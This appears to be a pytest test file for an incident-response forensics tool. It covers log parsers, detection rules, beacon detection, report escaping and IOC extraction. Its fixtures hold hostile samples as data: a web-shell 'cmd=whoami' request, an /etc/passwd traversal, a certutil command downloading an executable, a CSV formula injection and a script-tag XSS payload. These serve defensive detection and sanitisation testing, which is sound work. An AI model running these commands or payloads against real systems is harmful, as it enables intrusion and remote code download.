import json
from datetime import datetime, timedelta, timezone

from forensics_agent import demo
from forensics_agent.analysis import attack_navigator_layer, diff_analyses, export_timeline_csv
from forensics_agent.cli import main, run_analysis
from forensics_agent.detections import detect_beacons, detect_impossible_travel, load_custom_rules
from forensics_agent.evidence import Case
from forensics_agent.graph import build_attack_graph, to_mermaid
from forensics_agent.html_report import render_html
from forensics_agent.parsers import Event
from forensics_agent.recover import extract_iocs
from forensics_agent.tools import Toolbox


def test_gcp_audit_parser_and_detections(tmp_path):
    log = tmp_path / "gcp.json"
    log.write_text(json.dumps({
        "entries": [
            {
                "timestamp": "2026-03-01T10:00:00Z",
                "protoPayload": {
                    "methodName": "google.iam.admin.v1.CreateServiceAccountKey",
                    "authenticationInfo": {"principalEmail": "ops@example.com"},
                    "requestMetadata": {"callerIp": "203.0.113.55"},
                    "request": {"name": "projects/prod/serviceAccounts/ci"},
                },
                "resource": {"labels": {"project_id": "gcp-prod"}},
            },
            {
                "timestamp": "2026-03-01T10:02:00Z",
                "protoPayload": {
                    "methodName": "google.logging.v2.ConfigServiceV2.DeleteSink",
                    "authenticationInfo": {"principalEmail": "ops@example.com"},
                    "requestMetadata": {"callerIp": "203.0.113.55"},
                    "status": {"code": 7, "message": "PERMISSION_DENIED"},
                },
                "resource": {"labels": {"project_id": "gcp-prod"}},
            },
        ]
    }))
    case = Case.create(tmp_path / "c", "IR-GCP-1", "Acme", "Analyst")
    case.add_evidence(log, "gcp_audit", "gcp-prod")
    _, a = run_analysis(case, say=lambda *_: None)
    rules = {f["rule"] for f in a["findings"]}
    assert "cloud-key" in rules
    assert "cloud-log-off-denied" in rules


def test_paloalto_csv_parser(tmp_path):
    log = tmp_path / "panos.csv"
    row = [""] * 35
    row[1] = "2026/03/02 12:00:00"
    row[3] = "TRAFFIC"
    row[4] = "end"
    row[6] = "2026/03/02 12:00:00"
    row[7] = "10.0.0.5"
    row[8] = "198.51.100.88"
    row[12] = "CORP\\jdoe"
    row[14] = "ssl"
    row[30] = "allow"
    row[32] = "2000000000"
    log.write_text(",".join(row) + "\n")
    case = Case.create(tmp_path / "c", "IR-PA-1", "Acme", "Analyst")
    case.add_evidence(log, "paloalto", "fw-pa01")
    store, a = run_analysis(case, say=lambda *_: None)
    evs = store.all()
    assert len(evs) == 1
    assert evs[0].type == "network" and evs[0].bytes_out == 2_000_000_000
    assert a["exfiltration"]["transfers"][0]["to"] == "198.51.100.88"


def test_web_access_parser_and_exploit_rules(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '203.0.113.99 - - [02/Mar/2026:14:20:01 +0000] "GET /upload/s.php?cmd=whoami HTTP/1.1" 200 128 "-" "curl/8.0"\n'
        '203.0.113.99 - - [02/Mar/2026:14:20:05 +0000] "GET /../../../../etc/passwd HTTP/1.1" 404 512 "-" "curl/8.0"\n'
    )
    case = Case.create(tmp_path / "c", "IR-WEB-1", "Acme", "Analyst")
    case.add_evidence(log, "web_access", "web01")
    _, a = run_analysis(case, say=lambda *_: None)
    rules = {f["rule"] for f in a["findings"]}
    assert "web-shell-exec" in rules
    assert "web-exploit-probe" in rules


def test_custom_rules_loader_and_detection(tmp_path):
    rules_file = tmp_path / "rules.json"
    rules_file.write_text(json.dumps({
        "rules": [{
            "rule": "custom-certutil",
            "title": "Certutil download observed",
            "tactic": "Command and Control",
            "technique": "T1105",
            "severity": "high",
            "types": ["process"],
            "pattern": r"certutil.*-urlcache",
        }]
    }))
    loaded = load_custom_rules(rules_file)
    assert len(loaded) == 1

    log = tmp_path / "win.jsonl"
    log.write_text(json.dumps({"Event": {
        "System": {"EventID": 4688, "Channel": "Security", "Computer": "WIN01",
                   "TimeCreated": {"#attributes": {"SystemTime": "2026-03-03T01:00:00Z"}}},
        "EventData": {"SubjectUserName": "bob", "NewProcessName": "certutil.exe",
                      "CommandLine": "certutil -urlcache -split -f http://203.0.113.10/p.exe"},
    }}) + "\n")
    case = Case.create(tmp_path / "c", "IR-R-1", "Acme", "Analyst")
    case.add_evidence(log, "windows", "WIN01")
    _, a = run_analysis(case, say=lambda *_: None, rules_path=str(rules_file))
    assert any(f["rule"] == "custom-certutil" for f in a["findings"])


def test_beacon_and_impossible_travel_detection(tmp_path):
    case = Case.create(tmp_path / "c", "IR-B-1", "Acme", "Analyst",
                       known_good={"198.51.100.200/32": "Backup"})
    t0 = datetime(2026, 3, 4, 0, 0, 0, tzinfo=timezone.utc)
    evs = []
    # Periodic beacon every 60s to unknown external IP
    for i in range(10):
        t = (t0 + timedelta(seconds=60 * i)).isoformat().replace("+00:00", "Z")
        evs.append(Event(ts=t, host="FW1", kind="firewall", type="network", evidence="EV001", record=i + 1,
                         src_ip="10.0.0.10", dst_ip="203.0.113.77", bytes_out=512).finish())
    # Periodic traffic to known-good backup must be excluded
    for i in range(10):
        t = (t0 + timedelta(seconds=60 * i)).isoformat().replace("+00:00", "Z")
        evs.append(Event(ts=t, host="FW1", kind="firewall", type="network", evidence="EV001", record=100 + i,
                         src_ip="10.0.0.12", dst_ip="198.51.100.200", bytes_out=10000).finish())
    beacons = detect_beacons(evs, case)
    assert len(beacons) == 1 and beacons[0]["dst_ip"] == "203.0.113.77" and beacons[0]["jitter_cv"] == 0.0

    # Impossible travel: same user, 2 external IPs within 20 min
    logins = [
        Event(ts="2026-03-04T02:00:00Z", host="VPN1", kind="firewall", type="auth_success",
              evidence="EV001", record=200, user="alice", src_ip="203.0.113.10").finish(),
        Event(ts="2026-03-04T02:20:00Z", host="VPN1", kind="firewall", type="auth_success",
              evidence="EV001", record=201, user="alice", src_ip="198.51.100.44").finish(),
    ]
    travel = detect_impossible_travel(logins, case)
    assert len(travel) == 1 and travel[0]["gap_minutes"] == 20.0


def test_attack_graph_exports_html_xss_safety_and_diff(tmp_path):
    case = demo.make_case(tmp_path)
    store, a = run_analysis(case, say=lambda *_: None)

    # New export artifacts exist
    assert (case.out / "attack_navigator.json").exists()
    assert (case.out / "attack_graph.json").exists()
    assert (case.out / "attack_graph.mmd").exists()
    assert (case.out / "timeline.csv").exists()

    # Mermaid & Navigator schema
    mmd = to_mermaid(a["attack_graph"])
    assert mmd.startswith("flowchart LR")
    layer = attack_navigator_layer(a["findings"], case)
    assert layer["domain"] == "enterprise-attack" and layer["techniques"]
    assert a["host_scores"] and a["host_scores"][0]["score"] > 0

    # Timeline CSV formula safety
    bad_ev = Event(ts="2026-03-05T00:00:00Z", host="H1", kind="linux", type="process",
                   evidence="EV999", record=1, command="=CMD|' /C calc'!A0").finish()
    csv_text = export_timeline_csv([{"id": "F01", "first": bad_ev.ts, "severity": "high",
                                     "hosts": ["H1"], "users": [], "tactic": "Execution",
                                     "technique": "T1059", "title": "test", "detail": "=1+1",
                                     "events": [bad_ev.id]}], [bad_ev])
    assert "'=1+1" in csv_text or "'=CMD" in csv_text

    # HTML report escapes hostile payloads
    evil = json.loads(json.dumps(a))
    evil["findings"][0]["title"] = "<script>alert(1)</script>"
    html_out = render_html(case, store, evil)
    assert "<script>alert(1)</script>" not in html_out
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html_out
    assert "http://" not in html_out.split("</style>")[0]  # no external CSS/font links

    # Diff detects new findings
    changed = json.loads(json.dumps(a))
    changed["event_count"] += 5
    changed["findings"].append({
        "rule": "new-test-rule", "hosts": ["FS01"], "first": "2026-11-15T05:00:00Z",
        "severity": "high", "title": "New hit", "tactic": "Impact", "technique": "T1486",
    })
    d = diff_analyses(a, changed)
    assert d["events_delta"] == 5 and len(d["new_findings"]) == 1


def test_new_toolbox_tools_and_strings_ioc(tmp_path):
    case = demo.make_case(tmp_path)
    store, a = run_analysis(case, say=lambda *_: None)
    box = Toolbox(case, store, a)

    out, bad = box.call("attack_paths", {})
    assert not bad and "paths" in json.loads(out)

    out, bad = box.call("beaconing", {})
    assert not bad and "beacons" in json.loads(out)

    out, bad = box.call("host_profile", {"host": "FS01"})
    assert not bad and json.loads(out)["host"] == "FS01"

    eid = a["entry_points"][0]["events"][0]
    out, bad = box.call("event_window", {"id": eid, "minutes": 5})
    assert not bad and json.loads(out)["total"] >= 1

    # Raw binary IOC string scanner
    blob = tmp_path / "mem.raw"
    blob.write_bytes(b"\x00\x00http://203.0.113.88/beacon\x00ops@example.com\x00C:\\ProgramData\\rclone.exe\x00")
    found = extract_iocs(blob)
    types = {r["type"] for r in found}
    assert {"url", "ipv4", "email", "win_path"} <= types

    # CLI smoke checks (no API)
    main(["graph", str(case.root), "--mermaid"])
    main(["search", str(case.root), "--text", "rclone"])
    main(["strings", str(blob), "--limit", "10"])
